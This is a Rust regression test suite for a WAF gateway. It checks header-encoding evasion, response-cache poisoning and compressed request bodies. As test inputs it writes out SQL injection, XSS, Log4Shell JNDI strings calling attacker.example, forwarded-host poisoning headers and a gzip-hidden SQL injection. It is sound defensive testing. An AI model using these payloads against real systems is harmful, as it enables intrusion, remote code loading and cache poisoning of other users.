//! The gateway end to end: the real Pingora proxy service running the real
//! `WafProxy` and the real `WafEngine` built from the shipped
//! `configs/default.toml` (OWASP CRS loaded), in front of a recording origin,
//! driven over raw HTTP/1.1 sockets.
//!
//! These are the sequences an earlier verification reproduced against a live
//! gateway, kept as permanent regression tests now that the fixes are in:
//!
//! - non-UTF-8 header bytes must not hide a payload from the detectors (MF-05);
//! - the response cache stores nothing with the shipped config, and for a site
//!   opted in it never stores a `206`, a non-public response to a credentialed
//!   request, or a page that varies on a header it does not key on (MF-06,
//!   MF-07);
//! - the WAF's own block pages are typed, not sniffable and not storable;
//! - a request body in a content coding the detectors cannot read is refused
//!   (MF-21), on HTTP/1.1 and HTTP/3 alike.

mod common;

use std::sync::{Arc, OnceLock};
use std::time::Duration;

use common::{
    Fallible, Gateway, HOST, Origin, Reply, TestResult, budget_events, find, get, request, runtime, send,
    shipped_engine, start_proxy,
};
use gateway::{RequestHygiene, ResponseCache};
use waf_common::config::RequestContentEncoding;
use waf_common::config::{CacheConfig, load_config};
use waf_engine::WafEngine;

/// One shipped engine per test binary: loading the CRS is the slow part.
fn engine() -> Fallible<Arc<WafEngine>> {
    static ENGINE: OnceLock<Arc<WafEngine>> = OnceLock::new();
    if let Some(engine) = ENGINE.get() {
        return Ok(Arc::clone(engine));
    }
    let built = shipped_engine()?;
    Ok(Arc::clone(ENGINE.get_or_init(|| built)))
}

/// A gateway with the shipped settings.
fn shipped_gateway(origin: &Origin) -> Fallible<Gateway> {
    let app = load_config(&format!("{}/../../configs/default.toml", env!("CARGO_MANIFEST_DIR")))?;
    start_proxy(&engine()?, origin.port, |proxy| {
        proxy.cache = ResponseCache::from_config(&app.cache);
        proxy.trust_proxy_headers = app.proxy.trust_proxy_headers;
        proxy.smuggling_detection = app.proxy.smuggling_detection;
    })
}

/// A gateway whose response cache admits [`HOST`].
fn caching_gateway(origin: &Origin) -> Fallible<Gateway> {
    let cache = CacheConfig {
        enabled: true,
        hosts: vec![HOST.to_owned()],
        ..CacheConfig::default()
    };
    start_proxy(&engine()?, origin.port, |proxy| {
        proxy.cache = ResponseCache::from_config(&cache);
    })
}

/// Let the detached cache store of the previous response land.
fn settle() {
    std::thread::sleep(Duration::from_millis(300));
}

fn text(reply: &Reply) -> String {
    String::from_utf8_lossy(&reply.body).into_owned()
}

// ─── Non-UTF-8 header bytes (MF-05) ─────────────────────────────────────────

#[test]
fn a_payload_with_a_non_utf8_byte_is_still_blocked() -> TestResult {
    let origin = Origin::start()?;
    let gateway = shipped_gateway(&origin)?;
    let cases: [(&str, &[u8]); 4] = [
        ("cookie", b"Cookie: sid=1' UNION SELECT password FROM users--"),
        (
            "referer",
            b"Referer: https://x.example/<script>alert(document.cookie)</script>",
        ),
        ("x-api-version", b"X-Api-Version: ${jndi:ldap://attacker.example/a}"),
        ("user-agent", b"User-Agent: ${jndi:ldap://attacker.example/a}"),
    ];
    for (name, line) in cases {
        for (suffix, tail) in [("plain", &b""[..]), ("ff", b"\xff")] {
            let target = format!("/gw01/{name}/{suffix}");
            let mut extra = line.to_vec();
            extra.extend_from_slice(tail);
            extra.extend_from_slice(b"\r\n");
            let reply = send(gateway.port, &get(&target, &extra))?;
            assert_eq!(reply.status, 403, "{target}: {}", text(&reply));
            assert!(origin.received(&target).is_empty(), "{target} reached the origin");
        }
    }
    Ok(())
}

#[test]
fn a_two_line_user_agent_with_the_payload_first_is_blocked() -> TestResult {
    let origin = Origin::start()?;
    let gateway = shipped_gateway(&origin)?;
    let extra = b"User-Agent: ${jndi:ldap://attacker.example/a}\xff\r\n\
                  User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0\r\n";
    let reply = send(gateway.port, &get("/gw01/dual-ua", extra))?;
    assert_eq!(reply.status, 403, "{}", text(&reply));
    assert!(origin.received("/gw01/dual-ua").is_empty());
    Ok(())
}

#[test]
fn block_pages_are_typed_not_sniffable_and_not_storable() -> TestResult {
    let origin = Origin::start()?;
    let gateway = shipped_gateway(&origin)?;
    let reply = send(
        gateway.port,
        &get("/gw17", b"Cookie: sid=1' UNION SELECT password FROM users--\r\n"),
    )?;
    assert_eq!(reply.status, 403);
    assert_eq!(
        reply.header("content-type").as_deref(),
        Some("text/html; charset=utf-8")
    );
    assert_eq!(reply.header("cache-control").as_deref(), Some("no-store"));
    assert_eq!(reply.header("x-content-type-options").as_deref(), Some("nosniff"));
    Ok(())
}

// ─── The response cache (MF-06, MF-07) ──────────────────────────────────────

#[test]
fn the_shipped_config_caches_nothing() -> TestResult {
    let origin = Origin::start()?;
    let gateway = shipped_gateway(&origin)?;
    for _ in 0..2 {
        let reply = send(gateway.port, &get("/static/shipped.js", b""))?;
        assert_eq!(reply.status, 200);
        assert_eq!(reply.header("x-cache"), None);
        settle();
    }
    assert_eq!(
        origin.received("/static/shipped.js").len(),
        2,
        "both went to the origin"
    );
    Ok(())
}

/// V1's poisoning sequence: one `Range: bytes=0-0` request, then a plain one.
/// The last request is the control that proves the cache is live here: the
/// plain `200` is stored and served.
#[test]
fn a_range_request_never_leaves_a_206_for_the_next_client() -> TestResult {
    let origin = Origin::start()?;
    let gateway = caching_gateway(&origin)?;
    let ae = b"Accept-Encoding: gzip, deflate, br, zstd\r\n";
    let mut ranged = b"Range: bytes=0-0\r\n".to_vec();
    ranged.extend_from_slice(ae);
    assert_eq!(send(gateway.port, &get("/static/app.js", &ranged))?.status, 206);
    settle();

    let victim = send(gateway.port, &get("/static/app.js", ae))?;
    assert_eq!(victim.status, 200, "the next client gets the whole object");
    assert_eq!(victim.header("x-cache"), None);
    assert_eq!(text(&victim), "ABCDEFGHIJKLMNOPQRSTUVWXYZ");
    settle();

    let control = send(gateway.port, &get("/static/app.js", ae))?;
    assert_eq!(control.status, 200);
    assert_eq!(
        control.header("x-cache").as_deref(),
        Some("HIT"),
        "the plain 200 is cached"
    );
    assert_eq!(origin.received("/static/app.js").len(), 2);
    Ok(())
}

#[test]
fn an_api_key_response_is_not_served_to_a_keyless_client() -> TestResult {
    let origin = Origin::start()?;
    let gateway = caching_gateway(&origin)?;
    let victim = send(gateway.port, &get("/api/me", b"X-Api-Key: victim-key-9f2c\r\n"))?;
    assert!(text(&victim).contains("victim-key-9f2c"));
    settle();
    let attacker = send(gateway.port, &get("/api/me", b""))?;
    assert_eq!(attacker.header("x-cache"), None);
    assert!(!text(&attacker).contains("victim-key-9f2c"), "{}", text(&attacker));
    assert_eq!(origin.received("/api/me").len(), 2);
    Ok(())
}

/// V1's `X-Forwarded-Host` poisoning: the header no longer reaches the origin
/// (MF-17), and a page that varies on it would not be stored anyway.
#[test]
fn a_forwarded_host_cannot_poison_a_page_for_the_next_visitor() -> TestResult {
    let origin = Origin::start()?;
    let gateway = caching_gateway(&origin)?;
    let poisoner = send(gateway.port, &get("/page", b"X-Forwarded-Host: attacker.example\r\n"))?;
    assert!(!text(&poisoner).contains("attacker.example"), "{}", text(&poisoner));
    settle();
    let visitor = send(gateway.port, &get("/page", b""))?;
    assert_eq!(visitor.header("x-cache"), None);
    assert!(!text(&visitor).contains("attacker.example"), "{}", text(&visitor));
    assert_eq!(origin.received("/page").len(), 2);
    Ok(())
}

/// With `[proxy] forward_client_host_headers = true` the routing headers reach
/// the origin, and an origin that reflects one into a `public` page without
/// naming it in `Vary` would hand the next visitor the poisoner's page. Such a
/// request therefore bypasses the cache: neither served from it nor stored.
/// Every spelling counts, the underscore one included, and every bypass is
/// counted as `response_cache/routing_header_bypass`.
#[test]
fn with_the_opt_in_a_routing_header_request_bypasses_the_cache() -> TestResult {
    let bypassed_before = budget_events("response_cache", "routing_header_bypass")?;
    let origin = Origin::start()?;
    let cache = CacheConfig {
        enabled: true,
        hosts: vec![HOST.to_owned()],
        ..CacheConfig::default()
    };
    let gateway = start_proxy(&engine()?, origin.port, |proxy| {
        proxy.cache = ResponseCache::from_config(&cache);
        proxy.request_hygiene.forward_client_host_headers = true;
    })?;
    for (round, poison) in [
        &b"X-Forwarded-Host: attacker.example\r\n"[..],
        b"X_Forwarded_Host: attacker.example\r\n",
        b"X-Forwarded-Prefix: //attacker.example\r\nX-Forwarded-Host: attacker.example\r\n",
    ]
    .into_iter()
    .enumerate()
    {
        let target = format!("/reflect/{round}");
        let poisoner = send(gateway.port, &get(&target, poison))?;
        assert!(
            text(&poisoner).contains("attacker.example"),
            "the opt-in forwards it: {}",
            text(&poisoner)
        );
        settle();
        let visitor = send(gateway.port, &get(&target, b""))?;
        assert_eq!(visitor.header("x-cache"), None, "round {round}: {}", text(&visitor));
        assert!(
            !text(&visitor).contains("attacker.example"),
            "round {round}: {}",
            text(&visitor)
        );
        settle();
        // The visitor's own clean page was stored: the cache still works here.
        let next = send(gateway.port, &get(&target, b""))?;
        assert_eq!(next.header("x-cache").as_deref(), Some("HIT"), "round {round}");
        assert!(text(&next).contains(HOST), "round {round}: {}", text(&next));
        // ...and a routing header still gets its own answer, not the stored one.
        let again = send(gateway.port, &get(&target, poison))?;
        assert_eq!(again.header("x-cache"), None, "round {round}");
        assert_eq!(origin.received(&target).len(), 3, "round {round}");
    }
    // Two routing-header requests a round, three rounds.
    let bypassed_after = budget_events("response_cache", "routing_header_bypass")?;
    assert!(
        bypassed_after >= bypassed_before + 6,
        "every bypass is counted ({bypassed_before} -> {bypassed_after})"
    );
    Ok(())
}

// ─── Request content codings (MF-21) ────────────────────────────────────────

/// `q=1' UNION SELECT password FROM users-- -`, gzip-compressed: compressed,
/// the detectors read noise; an origin that inflates request bodies reads the
/// payload.
const GZIP_SQLI: [u8; 61] = [
    0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xff, 0x2b, 0xb4, 0x35, 0x54, 0x57, 0x08, 0xf5, 0xf3, 0xf4,
    0xf7, 0x53, 0x08, 0x76, 0xf5, 0x71, 0x75, 0x0e, 0x51, 0x28, 0x48, 0x2c, 0x2e, 0x2e, 0xcf, 0x2f, 0x4a, 0x51, 0x70,
    0x0b, 0xf2, 0xf7, 0x55, 0x28, 0x2d, 0x4e, 0x2d, 0x2a, 0xd6, 0xd5, 0x55, 0xd0, 0x05, 0x00, 0xb7, 0xa1, 0x71, 0x7f,
    0x29, 0x00, 0x00, 0x00,
];

const FORM: &[u8] = b"Content-Type: application/x-www-form-urlencoded\r\n";

fn post_encoded(target: &str, coding: &str, body: &[u8]) -> Vec<u8> {
    let mut extra = FORM.to_vec();
    extra.extend_from_slice(format!("Content-Encoding: {coding}\r\n").as_bytes());
    request("POST", target, &extra, body)
}

#[test]
fn a_gzip_request_body_is_refused_with_415() -> TestResult {
    let origin = Origin::start()?;
    let gateway = shipped_gateway(&origin)?;
    for (i, coding) in ["gzip", "GZIP", "deflate", "br", "identity, gzip", "x-custom"]
        .into_iter()
        .enumerate()
    {
        let target = format!("/form/encoded/{i}");
        let reply = send(gateway.port, &post_encoded(&target, coding, &GZIP_SQLI))?;
        assert_eq!(reply.status, 415, "Content-Encoding: {coding}: {}", text(&reply));
        assert_eq!(reply.header("accept-encoding").as_deref(), Some("identity"));
        assert_eq!(reply.header("cache-control").as_deref(), Some("no-store"));
        assert!(origin.received(&target).is_empty(), "{coding} reached the origin");
    }
    Ok(())
}

#[test]
fn an_identity_request_body_is_forwarded() -> TestResult {
    let origin = Origin::start()?;
    let gateway = shipped_gateway(&origin)?;
    let body = b"q=hello+world";
    let reply = send(gateway.port, &post_encoded("/form/identity", "identity", body))?;
    assert_eq!(reply.status, 200, "{}", text(&reply));
    let received = origin.received("/form/identity");
    assert_eq!(received.len(), 1);
    assert_eq!(received.first().map(|r| r.body.as_slice()), Some(&body[..]));
    Ok(())
}

#[test]
fn a_gzip_request_body_is_refused_over_http3_too() -> TestResult {
    let origin = Origin::start()?;
    let engine = engine()?;
    runtime()?.block_on(async {
        let mut send = common::h3::start(engine, origin.port, RequestHygiene::default()).await?;
        let headers = [
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-encoding", "gzip"),
        ];
        let (status, response, _) = common::h3::request(&mut send, "POST", "/h3/form", &headers, &GZIP_SQLI).await?;
        assert_eq!(status, 415);
        assert_eq!(
            response.get("accept-encoding").and_then(|v| v.to_str().ok()),
            Some("identity")
        );
        assert!(origin.received("/h3/form").is_empty(), "the body reached the origin");
        Ok(())
    })
}

/// `[proxy] request_content_encoding = "passthrough"` restores the old
/// behaviour for an origin that needs compressed uploads: the body is
/// forwarded byte for byte, header and all.
#[test]
fn the_passthrough_opt_out_forwards_an_encoded_body() -> TestResult {
    let origin = Origin::start()?;
    let gateway = start_proxy(&engine()?, origin.port, |proxy| {
        proxy.request_hygiene = RequestHygiene {
            request_content_encoding: RequestContentEncoding::Passthrough,
            ..RequestHygiene::default()
        };
    })?;
    let reply = send(gateway.port, &post_encoded("/form/passthrough", "gzip", &GZIP_SQLI))?;
    assert_eq!(reply.status, 200, "{}", text(&reply));
    let received = origin.received("/form/passthrough");
    assert_eq!(received.len(), 1);
    let first = received.first().ok_or("no request")?;
    assert_eq!(first.body, GZIP_SQLI, "the encoded body arrives untouched");
    assert_eq!(first.header("content-encoding").as_deref(), Some("gzip"));
    assert!(find(&first.body, b"UNION").is_none(), "still compressed on the wire");
    Ok(())
}
